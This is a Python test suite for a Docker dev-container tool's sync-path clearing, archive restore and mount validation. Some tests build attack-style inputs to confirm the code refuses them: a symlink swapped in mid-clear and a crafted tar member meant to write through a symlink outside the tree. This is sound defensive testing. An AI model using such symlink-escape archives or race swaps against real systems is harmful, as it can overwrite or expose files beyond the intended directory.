"""Tests for djinn_in_a_box.core.docker module."""

import errno
import io
import json
import os
import re
import socket
import subprocess
import sys
import tarfile
import tempfile
from collections.abc import Callable
from itertools import permutations
from pathlib import Path
from typing import Any
from unittest.mock import MagicMock, patch

import pytest
import yaml

import djinn_in_a_box.config.zones as zones_mod
import djinn_in_a_box.core.docker as docker_mod
from djinn_in_a_box.config.loader import load_config, save_config
from djinn_in_a_box.config.models import AppConfig, BuildConfig, ShellConfig
from djinn_in_a_box.config.zones import ZoneAssignments, ZoneName
from djinn_in_a_box.core import contained_paths
from djinn_in_a_box.core.docker import (
    ContainerMount,
    ContainerOptions,
    DockerMode,
    MountCollisionError,
    MountSpecificationError,
    RuntimeMountSpecificationError,
    WorkflowImageCompatibility,
    backup_sync_path,
    backup_volume,
    build_compose_env,
    clear_sync_path,
    compose_build,
    compose_down,
    compose_run,
    compose_up_detached,
    delete_volumes,
    ensure_network,
    extract_sync_path_name,
    get_compose_files,
    get_config_root,
    get_existing_sync_paths_by_category,
    get_existing_volumes_by_category,
    get_running_containers,
    get_shell_mount_args,
    get_sync_paths_to_clear_by_category,
    get_zone_overlay_mount_args,
    is_background_process_group,
    is_container_running,
    is_sync_archive,
    parse_mount_spec,
    resolve_container_mounts,
    restore_sync_path,
    restore_volume,
    validate_container_mounts,
    workflow_image_compatible,
)
from djinn_in_a_box.core.exceptions import ZoneConfigurationError

pytestmark = pytest.mark.usefixtures("legacy_guest_inputs")


def _empty_mount_args(_config: AppConfig | None = None) -> list[str]:
    return []


def _deny_empty_placeholder_removal(
    monkeypatch: pytest.MonkeyPatch, placeholder: Path, denied_errno: int
) -> None:
    original_rmdir = docker_mod.os.rmdir

    def deny_placeholder_removal(path: str, *args: object, **kwargs: object) -> None:
        if Path(path).name == placeholder.name:
            raise PermissionError(denied_errno, "Docker-owned mount placeholder")
        original_rmdir(path, *args, **kwargs)

    monkeypatch.setattr(docker_mod.os, "rmdir", deny_placeholder_removal)


@pytest.mark.parametrize("denied_errno", [errno.EACCES, errno.EBUSY, errno.EPERM])
def test_clear_sync_path_preserves_an_empty_nonremovable_mount_placeholder(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, denied_errno: int
) -> None:
    sync_path = tmp_path / "claude"
    placeholder = sync_path / "plugins" / "marketplaces"
    placeholder.mkdir(parents=True)
    removable = sync_path / "credentials.json"
    removable.write_text("remove me")
    _deny_empty_placeholder_removal(monkeypatch, placeholder, denied_errno)

    assert clear_sync_path(sync_path) is True
    assert placeholder.is_dir()
    assert not removable.exists()


@pytest.mark.parametrize("denied_errno", [errno.EACCES, errno.EBUSY, errno.EPERM])
def test_restore_sync_path_preserves_an_empty_nonremovable_mount_placeholder(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, denied_errno: int
) -> None:
    config_root = tmp_path / "config"
    sync_path = config_root / "claude"
    placeholder = sync_path / "plugins" / "marketplaces"
    placeholder.mkdir(parents=True)
    stale = sync_path / "stale.json"
    stale.write_text("remove me")
    staging = tmp_path / "staging"
    staging.mkdir()
    restored = tmp_path / "restored.json"
    restored.write_text("restore me")
    archive = staging / "djinn-sync-claude.tar.gz"
    with tarfile.open(archive, "w:gz") as output:
        output.add(restored, arcname=restored.name)
    projects = tmp_path / "projects"
    projects.mkdir()
    config = AppConfig(code_dir=projects, config_root=config_root)
    _deny_empty_placeholder_removal(monkeypatch, placeholder, denied_errno)

    result = restore_sync_path("claude", staging, config)

    assert result.success
    assert placeholder.is_dir()
    assert not stale.exists()
    assert (sync_path / restored.name).read_text() == "restore me"


@pytest.mark.parametrize("kind", ["link", "dangling", "file", "fifo"])
@pytest.mark.parametrize("operation", ["clear", "restore"])
def test_sync_operations_refuse_wrong_type_roots(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, kind: str, operation: str
) -> None:
    root = tmp_path / "config"
    root.mkdir()
    target = root / "claude"
    outside = tmp_path / "outside"
    outside.mkdir(mode=0o755)
    (outside / "keep").write_bytes(b"outside bytes")
    before = (outside.stat().st_mode, (outside / "keep").stat().st_mode)
    if kind in {"link", "dangling"}:
        target.symlink_to(outside if kind == "link" else outside / "missing")
    elif kind == "fifo":
        os.mkfifo(target)
    else:
        target.write_bytes(b"wrong type")
    monkeypatch.setenv("DJINN_CONFIG_ROOT", str(root))
    with (
        patch.object(docker_mod, "_run_captured") as extract,
        patch.object(docker_mod, "clear_directory", wraps=docker_mod.clear_directory) as clear,
    ):
        if operation == "clear":
            with patch.object(docker_mod, "warning") as warn:
                assert clear_sync_path(target) is False
            messages = [call.args[0] for call in warn.call_args_list]
            assert messages[0].startswith(f"Failed to clear sync path '{target}':")
            assert messages[1:] == [f"Replace {target} with a real directory, then retry."]
        else:
            staging = tmp_path / "staging"
            staging.mkdir()
            (staging / "djinn-sync-claude.tar.gz").touch()
            result = restore_sync_path("claude", staging)
            assert not result.success
            assert not result.extraction_admitted
            assert str(target) in result.stderr
            assert (
                "symlink" if kind in {"link", "dangling"} else "not a directory"
            ) in result.stderr
            assert result.stderr.splitlines()[-1] == (
                f"Replace {target} with a real directory, then retry."
            )
            clear.assert_not_called()
        extract.assert_not_called()
    assert before == (outside.stat().st_mode, (outside / "keep").stat().st_mode)
    assert (outside / "keep").read_bytes() == b"outside bytes"


@pytest.mark.parametrize("failure", ["other-errno", "nonempty", "unlink", "no-errno"])
def test_clear_sync_path_removal_failures_warn_and_fail(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, failure: str
) -> None:
    root = tmp_path / "claude"
    entry = root / "entry"
    entry.mkdir(parents=True)
    real_rmdir = os.rmdir
    real_unlink = os.unlink

    def rmdir(name: Any, *args: Any, **kwargs: Any) -> None:
        if name == "entry":
            if failure == "nonempty":
                (entry / "arrived").write_bytes(b"content")
            if failure == "no-errno":
                raise PermissionError("synthetic permission error")
            raise OSError(errno.EIO if failure == "other-errno" else errno.EACCES, "denied")
        real_rmdir(name, *args, **kwargs)

    def unlink(name: Any, *args: Any, **kwargs: Any) -> None:
        if name == "entry":
            raise PermissionError(errno.EACCES, "denied")
        real_unlink(name, *args, **kwargs)

    if failure == "unlink":
        entry.rmdir()
        entry.write_bytes(b"unremovable")
        monkeypatch.setattr(contained_paths.os, "unlink", unlink)
    else:
        monkeypatch.setattr(contained_paths.os, "rmdir", rmdir)
    with patch.object(docker_mod, "warning") as warn:
        assert clear_sync_path(root) is False
    assert str(root) in warn.call_args.args[0]
    warn.assert_called_once()
    assert "Replace" not in warn.call_args.args[0]


@pytest.mark.parametrize("existing", [False, True])
def test_restore_creates_only_missing_root_before_clear_and_extract(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, existing: bool
) -> None:
    root = tmp_path / "config"
    target = root / "claude"
    if existing:
        target.mkdir(parents=True)
    staging = tmp_path / "staging"
    staging.mkdir()
    (staging / "djinn-sync-claude.tar.gz").touch()
    monkeypatch.setenv("DJINN_CONFIG_ROOT", str(root))
    real_mkdir = Path.mkdir
    calls: list[str] = []

    def mkdir(path: Path, *args: Any, **kwargs: Any) -> None:
        if path == target and not calls:
            assert kwargs == {"parents": True}
            calls.append("mkdir")
        real_mkdir(path, *args, **kwargs)

    def clear(path: Path) -> None:
        assert path == target and path.is_dir()
        calls.append("clear")

    def extract(argv: list[str], **kwargs: Any) -> docker_mod.RunResult:
        assert argv == ["tar", "xzf", str(staging / "djinn-sync-claude.tar.gz"), "-C", str(target)]
        assert kwargs == {"pass_fds": ()}
        calls.append("extract")
        return docker_mod.RunResult(1, stdout="partial", stderr="tar failed")

    monkeypatch.setattr(Path, "mkdir", mkdir)
    monkeypatch.setattr(docker_mod, "clear_directory", clear)
    monkeypatch.setattr(docker_mod, "_run_captured", extract)
    result = restore_sync_path("claude", staging)
    assert calls == (["clear", "extract"] if existing else ["mkdir", "clear", "extract"])
    assert result.extraction_admitted
    assert (result.returncode, result.stdout, result.stderr) == (1, "partial", "tar failed")


def test_clean_discovery_includes_all_lstat_entries(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = tmp_path / "config"
    root.mkdir()
    (root / "claude").symlink_to(tmp_path / "missing")
    (root / "codex").write_bytes(b"file")
    os.mkfifo(root / "opencode")
    (root / "gh").mkdir()
    (root / "age").symlink_to(root / "gh")
    monkeypatch.setenv("DJINN_CONFIG_ROOT", str(root))
    assert get_sync_paths_to_clear_by_category("credentials") == [
        root / name for name in ("claude", "codex", "opencode", "gh", "age")
    ]
    assert get_sync_paths_to_clear_by_category("repo-dotfiles") == []
    assert get_existing_sync_paths_by_category("credentials") == [root / "gh", root / "age"]


@pytest.mark.skipif(os.geteuid() == 0, reason="root bypasses filesystem EACCES")
def test_clean_discovery_keeps_inaccessible_candidates(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = tmp_path / "config"
    (root / "claude").mkdir(parents=True)
    monkeypatch.setenv("DJINN_CONFIG_ROOT", str(root))
    assert get_sync_paths_to_clear_by_category("credentials") == [root / "claude"]
    root.chmod(0)
    try:
        assert get_sync_paths_to_clear_by_category("credentials") == [
            root / name for name in ("claude", "codex", "opencode", "gh", "age")
        ]
    finally:
        root.chmod(0o700)


def test_clean_discovery_keeps_candidates_below_non_directory_root(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = tmp_path / "config"
    root.write_bytes(b"wrong type")
    monkeypatch.setenv("DJINN_CONFIG_ROOT", str(root))
    paths = get_sync_paths_to_clear_by_category("credentials")
    assert paths == [root / name for name in ("claude", "codex", "opencode", "gh", "age")]
    assert all(not clear_sync_path(path) for path in paths)
    assert root.read_bytes() == b"wrong type"


@pytest.mark.parametrize("operation", ["clear", "restore"])
def test_sync_operations_handle_tree_beyond_recursion_limit(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, operation: str
) -> None:
    root = tmp_path / "config"
    target = root / "claude"
    target.mkdir(parents=True)
    directories = [target / "tree"]
    directories[0].mkdir()
    for _ in range(sys.getrecursionlimit() + 11):
        directories.append(directories[-1] / "d")
        directories[-1].mkdir()
    (directories[-1] / "file").write_bytes(b"delete")
    monkeypatch.setenv("DJINN_CONFIG_ROOT", str(root))
    staging = tmp_path / "staging"
    staging.mkdir()
    (staging / "djinn-sync-claude.tar.gz").write_bytes(b"dummy archive")

    def extract(_argv: list[str], **_: Any) -> docker_mod.RunResult:
        assert list(target.iterdir()) == []
        return docker_mod.RunResult(0)

    fds = len(os.listdir("/proc/self/fd"))
    try:
        with patch.object(docker_mod, "_run_captured", side_effect=extract) as extraction:
            if operation == "clear":
                success = clear_sync_path(target)
                extraction.assert_not_called()
            else:
                result = restore_sync_path("claude", staging)
                success = result.success
                if success:
                    assert result.extraction_admitted
                    extraction.assert_called_once()
                else:
                    assert not result.extraction_admitted
                    assert "Failed to clear" in result.stderr
                    extraction.assert_not_called()
        if success:
            assert list(target.iterdir()) == []
        assert len(os.listdir("/proc/self/fd")) == fds
    finally:
        leaf = directories[-1] / "file"
        if leaf.exists():
            leaf.unlink()
        for directory in reversed(directories):
            if directory.is_dir():
                directory.rmdir()


def test_clear_sync_path_unlinks_nested_link_without_touching_target(tmp_path: Path) -> None:
    root = tmp_path / "claude"
    nested = root / "nested"
    nested.mkdir(parents=True)
    outside = tmp_path / "outside"
    outside.mkdir(mode=0o755)
    sentinel = outside / "keep"
    sentinel.write_bytes(b"outside bytes")
    before = (outside.stat().st_mode, sentinel.stat().st_mode)
    (nested / "link").symlink_to(outside)
    assert clear_sync_path(root)
    assert list(root.iterdir()) == []
    assert sentinel.read_bytes() == b"outside bytes"
    assert before == (outside.stat().st_mode, sentinel.stat().st_mode)


def test_clear_sync_path_stat_to_open_swap_is_refused(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = tmp_path / "claude"
    child = root / "child"
    child.mkdir(parents=True)
    outside = tmp_path / "outside"
    outside.mkdir(mode=0o755)
    sentinel = outside / "keep"
    sentinel.write_bytes(b"outside bytes")
    before = (outside.stat().st_mode, sentinel.stat().st_mode)
    real_stat = os.stat
    swapped = False

    def swap(name: Any, *args: Any, **kwargs: Any) -> os.stat_result:
        nonlocal swapped
        result = real_stat(name, *args, **kwargs)
        if name == "child" and kwargs.get("dir_fd") is not None and not swapped:
            swapped = True
            child.rename(root / "saved")
            child.symlink_to(outside)
        return result

    monkeypatch.setattr(contained_paths.os, "stat", swap)
    with patch.object(docker_mod, "warning") as warn:
        assert clear_sync_path(root) is False
    assert swapped
    assert [call.args[0] for call in warn.call_args_list] == [
        f"Failed to clear sync path '{root}': {root / 'child'}: symlink",
        "The sync tree changed during the clear while the dev container is running; "
        "stop it with `djinn clean` or retry.",
    ]
    assert sentinel.read_bytes() == b"outside bytes"
    assert before == (outside.stat().st_mode, sentinel.stat().st_mode)


@pytest.mark.parametrize("operation", ["clear", "restore"])
@pytest.mark.parametrize("readonly", [False, True])
def test_sync_clear_visits_later_link_after_preserved_placeholder(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, readonly: bool, operation: str
) -> None:
    if readonly and os.geteuid() == 0:
        pytest.skip("root bypasses the real EACCES permission check")
    root = tmp_path / "config" / "claude"
    parent = root / "parent"
    placeholder = parent / "a-placeholder"
    placeholder.mkdir(parents=True)
    outside = tmp_path / "outside"
    outside.mkdir(mode=0o755)
    sentinel = outside / "keep"
    sentinel.write_bytes(b"outside bytes")
    before = (outside.stat().st_mode, sentinel.stat().st_mode)
    link = parent / "z-link"
    link.symlink_to(outside)
    _deny_empty_placeholder_removal(monkeypatch, placeholder, errno.EACCES)
    monkeypatch.setenv("DJINN_CONFIG_ROOT", str(root.parent))
    staging = tmp_path / "staging"
    staging.mkdir()
    # No parent-directory entry: tar would follow z-link if clearing left it.
    with tarfile.open(staging / "djinn-sync-claude.tar.gz", "w:gz") as archive:
        member = tarfile.TarInfo("parent/z-link/keep")
        member.size = len(b"restored bytes")
        archive.addfile(member, io.BytesIO(b"restored bytes"))
    if readonly:
        parent.chmod(0o500)
    try:
        with patch.object(docker_mod, "_run_captured", wraps=docker_mod._run_captured) as extract:
            if operation == "clear":
                assert clear_sync_path(root) is (not readonly)
                extract.assert_not_called()
            else:
                result = restore_sync_path("claude", staging)
                assert result.success is (not readonly)
                assert result.extraction_admitted is (not readonly)
                if readonly:
                    extract.assert_not_called()
                else:
                    extract.assert_called_once()
                    assert (parent / "z-link/keep").read_bytes() == b"restored bytes"
        assert placeholder.is_dir()
        assert link.is_symlink() is readonly
        assert sentinel.read_bytes() == b"outside bytes"
        assert before == (outside.stat().st_mode, sentinel.stat().st_mode)
    finally:
        parent.chmod(0o700)


@pytest.mark.parametrize("failure", ["containment", "oserror"])
def test_restore_sync_path_refuses_clear_failure_before_extraction(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, failure: str
) -> None:
    root = tmp_path / "config"
    target = root / "claude"
    target.mkdir(parents=True)
    staging = tmp_path / "staging"
    staging.mkdir()
    (staging / "djinn-sync-claude.tar.gz").touch()
    monkeypatch.setenv("DJINN_CONFIG_ROOT", str(root))
    exc = (
        contained_paths.PathContainmentError(target, "symlink")
        if failure == "containment"
        else PermissionError(errno.EACCES, "denied")
    )
    with (
        patch.object(docker_mod, "clear_directory", side_effect=exc),
        patch.object(docker_mod, "_run_captured") as extract,
    ):
        result = restore_sync_path("claude", staging)
    assert not result.success
    assert not result.extraction_admitted
    assert "Failed to clear" in result.stderr
    if failure == "containment":
        assert result.stderr.splitlines()[-1] == (
            f"Replace {target} with a real directory, then retry."
        )
    else:
        assert "Replace" not in result.stderr
    extract.assert_not_called()


def test_restore_sync_path_reports_below_root_change_before_extraction(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = tmp_path / "config"
    target = root / "claude"
    target.mkdir(parents=True)
    child = target / "child"
    staging = tmp_path / "staging"
    staging.mkdir()
    (staging / "djinn-sync-claude.tar.gz").touch()
    monkeypatch.setenv("DJINN_CONFIG_ROOT", str(root))
    refusal = contained_paths.PathContainmentError(child, "symlink")
    with (
        patch.object(docker_mod, "clear_directory", side_effect=refusal),
        patch.object(docker_mod, "_run_captured") as extract,
    ):
        result = restore_sync_path("claude", staging)

    assert not result.success
    assert not result.extraction_admitted
    assert result.stderr == (
        f"Failed to clear {target}: {refusal}\n"
        "The sync tree changed during the clear while the dev container is running; "
        "stop it with `djinn clean` or retry."
    )
    extract.assert_not_called()


def _parse_dockerfile_symlink_line(line: str) -> list[tuple[str, str]]:
    """Return source and alias tokens from every ``ln`` symlink command on one line."""
    parsed: list[tuple[str, str]] = []
    for match in re.finditer(r"\bln\b([^;&|\n]*)", line):
        tokens = match.group(1).split()
        flags: list[str] = []
        while tokens and tokens[0].startswith("-") and tokens[0] != "\\":
            flags.append(tokens.pop(0))

        is_symlink = any(
            flag == "--symbolic"
            or flag.startswith("--symbolic-")
            or (flag.startswith("-") and not flag.startswith("--") and "s" in flag[1:])
            for flag in flags
        )
        if not is_symlink:
            continue

        path_tokens = [token for token in tokens if token != "\\"]
        if len(path_tokens) >= 2:
            parsed.append((path_tokens[0], path_tokens[1]))
    return parsed


def _assert_dockerfile_aliases_are_reserved(dockerfile: str, reserved: set[Path]) -> int:
    """Check every Dockerfile symlink alias against exact/ancestor reservations."""
    matched = 0
    home = Path("/home/dev")

    for line in dockerfile.splitlines():
        for source_token, alias_token in _parse_dockerfile_symlink_line(line):
            source = (
                home / source_token[2:] if source_token.startswith("~/") else Path(source_token)
            )
            alias = home / alias_token[2:] if alias_token.startswith("~/") else Path(alias_token)
            canonical_alias = docker_mod._resolve_image_aliases(alias)
            matched += 1
            source_contains_reserved_target = any(
                source == target or target.is_relative_to(source) for target in reserved
            )
            if source_contains_reserved_target:
                assert any(
                    canonical_alias == target or canonical_alias.is_relative_to(target)
                    for target in reserved
                ), (
                    f"Dockerfile alias {alias} points to reserved source/ancestor {source} "
                    "but is not itself reserved"
                )

    assert matched, "Dockerfile alias drift guard matched no symlink lines"
    return matched


def _assert_compose_anchor_uses_short_form(lines: list[str]) -> None:
    assert not any(re.match(r"\s*(?:-\s+)?type\s*:", line) for line in lines)


class TestParseMountSpec:
    """Tests for the public ``SRC[:DST[:ro|rw]]`` mount grammar."""

    @pytest.mark.parametrize(
        ("specification", "expected"),
        [
            ("/host/src", ("/host/src", None, False)),
            ("/host/src:/container/dst", ("/host/src", Path("/container/dst"), False)),
            ("/host/src:/container/dst:ro", ("/host/src", Path("/container/dst"), True)),
            ("/host/src:/container/dst:rw", ("/host/src", Path("/container/dst"), False)),
            ("/host/src:ro", ("/host/src", None, True)),
            ("/host/src:rw", ("/host/src", None, False)),
        ],
    )
    def test_parses_each_supported_field_count(
        self, specification: str, expected: tuple[str, Path | None, bool]
    ) -> None:
        assert parse_mount_spec(specification) == expected

    @pytest.mark.parametrize(
        "specification",
        ["", "/host/src:/container/dst:ro:extra"],
    )
    def test_rejects_invalid_field_counts(self, specification: str) -> None:
        with pytest.raises(MountSpecificationError, match="mount specification"):
            parse_mount_spec(specification)

    def test_rejects_relative_target(self) -> None:
        with pytest.raises(MountSpecificationError, match="absolute container path"):
            parse_mount_spec("/host/src:relative/path")

    def test_rejects_nul_in_target(self) -> None:
        with pytest.raises(MountSpecificationError, match="NUL"):
            parse_mount_spec("/host/src:/container/\x00dst")

    def test_rejects_unknown_mode(self) -> None:
        with pytest.raises(MountSpecificationError, match="expected 'ro' or 'rw'"):
            parse_mount_spec("/host/src:/container/dst:read-only")

    def test_collapses_leading_slashes_in_absolute_target(self) -> None:
        _, target, _ = parse_mount_spec("/host/src://home/dev/.claude")

        assert target == Path("/home/dev/.claude")

    def test_normalizes_parent_segments_in_absolute_target(self) -> None:
        _, target, _ = parse_mount_spec("/host/src:/home/dev/mount/../.claude")

        assert target == Path("/home/dev/.claude")

    @pytest.mark.parametrize(
        ("target", "expected"),
        [
            ("/home/dev/.config/claude/skills", Path("/home/dev/.claude/skills")),
            (
                "/var/run/user/1000/pulse/native",
                Path("/run/user/1000/pulse/native"),
            ),
            ("/var/run/user/1000/bus", Path("/run/user/1000/bus")),
            ("/var/run", Path("/run")),
        ],
    )
    def test_resolves_image_alias_subtrees(self, target: str, expected: Path) -> None:
        _, resolved, _ = parse_mount_spec(f"/host/src:{target}")

        assert resolved == expected


class TestResolveContainerMounts:
    """Tests for source resolution and deterministic automatic targets."""

    def test_derives_a_nonempty_target_for_root_source(self) -> None:
        mounts = resolve_container_mounts(("/",))

        assert mounts == (ContainerMount(source=Path("/"), target=Path("/home/dev/mount/root")),)

    def test_distinguishes_duplicate_basenames_with_one_parent(self, tmp_path: Path) -> None:
        first = tmp_path / "one" / "src"
        second = tmp_path / "two" / "src"
        first.mkdir(parents=True)
        second.mkdir(parents=True)

        mounts = resolve_container_mounts((str(first), str(second)))

        assert [mount.target for mount in mounts] == [
            Path("/home/dev/mount/src"),
            Path("/home/dev/mount/two-src"),
        ]

    def test_explicit_target_is_reserved_before_derived_target(self, tmp_path: Path) -> None:
        automatic = tmp_path / "customer" / "src"
        explicit = tmp_path / "other"
        automatic.mkdir(parents=True)
        explicit.mkdir()

        mounts = resolve_container_mounts((str(automatic), f"{explicit}:/home/dev/mount/src"))

        assert [mount.target for mount in mounts] == [
            Path("/home/dev/mount/customer-src"),
            Path("/home/dev/mount/src"),
        ]

    def test_numbers_the_third_duplicate_basename(self, tmp_path: Path) -> None:
        sources = [tmp_path / parent / "x" / "src" for parent in ("a", "b", "c")]
        for source in sources:
            source.mkdir(parents=True)

        mounts = resolve_container_mounts(tuple(str(source) for source in sources))

        assert [mount.target for mount in mounts] == [
            Path("/home/dev/mount/src"),
            Path("/home/dev/mount/x-src"),
            Path("/home/dev/mount/x-src-2"),
        ]

    def test_rejects_workspace_as_an_explicit_target(self, tmp_path: Path) -> None:
        with pytest.raises(MountSpecificationError, match="reserved for --here"):
            resolve_container_mounts((f"{tmp_path}:/home/dev/workspace",))

    @pytest.mark.parametrize("target", ["/proc", "/proc/1", "/sys", "/sys/kernel", "/dev"])
    def test_rejects_kernel_mount_targets(self, target: str) -> None:
        with pytest.raises(MountSpecificationError, match="not allowed"):
            parse_mount_spec(f"/host/source:{target}")


class TestMountTargetCollisions:
    """User mount targets may not hide a mount of this ``dev`` invocation."""

    @staticmethod
    def _without_runtime_mounts(monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(docker_mod, "get_shell_mount_args", _empty_mount_args)

    def test_mount_targets_from_args_accepts_long_volume_flag(self) -> None:
        assert docker_mod._mount_targets_from_args(
            ["--volume", "/host/source:/container/target:ro"]
        ) == [Path("/container/target")]

    @pytest.mark.parametrize("docker_mode", list(DockerMode), ids=lambda mode: mode.value)
    @pytest.mark.parametrize("root", docker_mod.MANAGED_VOLUME_REPAIR_TARGETS, ids=str)
    @pytest.mark.parametrize("child", [False, True], ids=["root", "child"])
    @pytest.mark.parametrize("mode", ["rw", "ro"])
    def test_rejects_managed_volume_repair_target(
        self,
        mock_app_config: AppConfig,
        tmp_path: Path,
        root: Path,
        child: bool,
        mode: str,
        docker_mode: DockerMode,
    ) -> None:
        target = root / "child" if child else root
        mounts = resolve_container_mounts((f"{tmp_path}:{target}:{mode}",))

        with pytest.raises(MountCollisionError) as exc_info:
            validate_container_mounts(
                mounts,
                mock_app_config,
                docker_mode,
                shell_args=[],
                sops_args=[],
                zone_overlay_targets=(),
            )

        assert str(exc_info.value) == (
            f"Mount {tmp_path} -> {target} conflicts with Djinn-managed path {root} "
            f"(conflict path: {root})"
        )

    @pytest.mark.parametrize("docker_mode", list(DockerMode), ids=lambda mode: mode.value)
    @pytest.mark.parametrize(
        "target", ["/run/djinn/agent-docker/child", "/var/run/djinn/agent-docker/child"]
    )
    def test_rejects_agent_docker_endpoint_child(
        self, mock_app_config: AppConfig, tmp_path: Path, docker_mode: DockerMode, target: str
    ) -> None:
        mounts = resolve_container_mounts((f"{tmp_path}:{target}",))

        with pytest.raises(MountCollisionError) as exc_info:
            validate_container_mounts(
                mounts,
                mock_app_config,
                docker_mode,
                shell_args=[],
                sops_args=[],
                zone_overlay_targets=(),
            )

        assert str(exc_info.value) == (
            f"Mount {tmp_path} -> /run/djinn/agent-docker/child conflicts with "
            "Djinn-managed path /run/djinn/agent-docker "
            "(conflict path: /run/djinn/agent-docker)"
        )

    @pytest.mark.parametrize(
        "root",
        [*docker_mod.MANAGED_TARGET_ROOTS, None],
        ids=lambda root: str(root) if root is not None else "existing-cache-other",
    )
    def test_allows_managed_root_sibling(
        self, mock_app_config: AppConfig, tmp_path: Path, root: Path | None
    ) -> None:
        target = (
            root.with_name(root.name + "2") if root is not None else Path("/home/dev/.cache/other")
        )
        mounts = resolve_container_mounts((f"{tmp_path}:{target}",))

        validate_container_mounts(
            mounts,
            mock_app_config,
            DockerMode.NONE,
            shell_args=[],
            sops_args=[],
            zone_overlay_targets=(),
        )

    def test_mount_targets_from_args_rejects_unknown_volume_flag(self) -> None:
        with pytest.raises(RuntimeMountSpecificationError, match="Unknown volume flag"):
            docker_mod._mount_targets_from_args(["--volumes-from", "other-container"])

    def test_mount_targets_from_args_rejects_missing_volume_specification(self) -> None:
        with pytest.raises(RuntimeMountSpecificationError, match="requires a specification"):
            docker_mod._mount_targets_from_args(["-v"])

    @pytest.mark.parametrize(
        "specification",
        ["/target", "/host:relative", "/host:/proc/../dev", "/host:/target:bad"],
    )
    def test_mount_targets_from_args_rejects_invalid_internal_specification(
        self, specification: str
    ) -> None:
        with pytest.raises(RuntimeMountSpecificationError):
            docker_mod._mount_targets_from_args(["-v", specification])

    def test_validator_normalizes_direct_container_mount_target(
        self, mock_app_config: AppConfig, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        self._without_runtime_mounts(monkeypatch)

        with pytest.raises(MountCollisionError, match=r"conflict path: /home/dev/\.claude"):
            validate_container_mounts(
                (ContainerMount(tmp_path, Path("/home/dev/tmp/../.claude")),),
                mock_app_config,
                DockerMode.NONE,
            )

    def test_validator_rejects_runtime_mount_over_compose_target(
        self, mock_app_config: AppConfig, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        self._without_runtime_mounts(monkeypatch)

        with pytest.raises(RuntimeMountSpecificationError, match="conflicts"):
            validate_container_mounts(
                (),
                mock_app_config,
                DockerMode.NONE,
                shell_args=["-v", "/host:/home/dev/.claude"],
            )

    @pytest.mark.parametrize("specification", ["/host:relative", "/host:/proc/../dev"])
    def test_validator_rejects_invalid_runtime_mount_target(
        self,
        specification: str,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        self._without_runtime_mounts(monkeypatch)

        with pytest.raises(RuntimeMountSpecificationError):
            validate_container_mounts(
                (),
                mock_app_config,
                DockerMode.NONE,
                shell_args=["-v", specification],
            )

    @pytest.mark.parametrize("target", ["/proc", "/sys/kernel", "/dev"])
    def test_validator_rejects_kernel_target_from_internal_mount(
        self,
        target: str,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
        tmp_path: Path,
    ) -> None:
        self._without_runtime_mounts(monkeypatch)

        with pytest.raises(MountSpecificationError, match="not allowed"):
            validate_container_mounts(
                (ContainerMount(tmp_path, Path(target)),),
                mock_app_config,
                DockerMode.NONE,
            )

    def test_rejects_exact_compose_target(
        self, mock_app_config: AppConfig, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        self._without_runtime_mounts(monkeypatch)
        mount = ContainerMount(tmp_path, Path("/home/dev/.claude"))

        with pytest.raises(MountCollisionError) as exc_info:
            validate_container_mounts((mount,), mock_app_config, DockerMode.NONE)

        assert str(tmp_path) in str(exc_info.value)
        assert "/home/dev/.claude" in str(exc_info.value)
        assert "conflict path: /home/dev/.claude" in str(exc_info.value)

    def test_rejects_parent_of_compose_target(
        self, mock_app_config: AppConfig, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        self._without_runtime_mounts(monkeypatch)
        mount = ContainerMount(tmp_path, Path("/home/dev"))

        with pytest.raises(MountCollisionError, match=r"conflict path: /home/dev/\.claude"):
            validate_container_mounts((mount,), mock_app_config, DockerMode.NONE)

    def test_rejects_child_of_host_bind(
        self, mock_app_config: AppConfig, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        self._without_runtime_mounts(monkeypatch)
        mount = ContainerMount(tmp_path, Path("/home/dev/projects/scratch"))

        with pytest.raises(
            MountCollisionError, match=f"inside host bind {mock_app_config.workspace_target}"
        ):
            validate_container_mounts((mount,), mock_app_config, DockerMode.NONE)

    @pytest.mark.parametrize("workspace", ["projects", "aimi"])
    @pytest.mark.parametrize("docker_mode", list(DockerMode))
    def test_workspace_mount_collisions_follow_mode(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
        workspace: str,
        docker_mode: DockerMode,
    ) -> None:
        self._without_runtime_mounts(monkeypatch)
        config = AppConfig.model_validate({"code_dir": tmp_path, "workspace": workspace})
        active = Path("/home/dev") / workspace
        inactive = Path("/home/dev/aimi" if workspace == "projects" else "/home/dev/projects")
        for target in (str(active), f"{active}/../{workspace}", str(active.parent)):
            mounts = resolve_container_mounts((f"{tmp_path}:{target}",))
            with pytest.raises(MountCollisionError, match="conflicts with reserved mount"):
                validate_container_mounts(mounts, config, docker_mode)

        with pytest.raises(MountCollisionError, match=f"inside host bind {active}"):
            validate_container_mounts(
                (ContainerMount(tmp_path, active / "child"),),
                config,
                docker_mode,
            )
        for target in (inactive, inactive / "child"):
            mounts = resolve_container_mounts((f"{tmp_path}:{target}",))
            validate_container_mounts(mounts, config, docker_mode)
        monkeypatch.chdir(tmp_path)
        mounts = resolve_container_mounts((str(tmp_path),), here=True)
        assert mounts[0].target == Path("/home/dev/workspace")
        assert mounts[1].target.is_relative_to(Path("/home/dev/mount"))
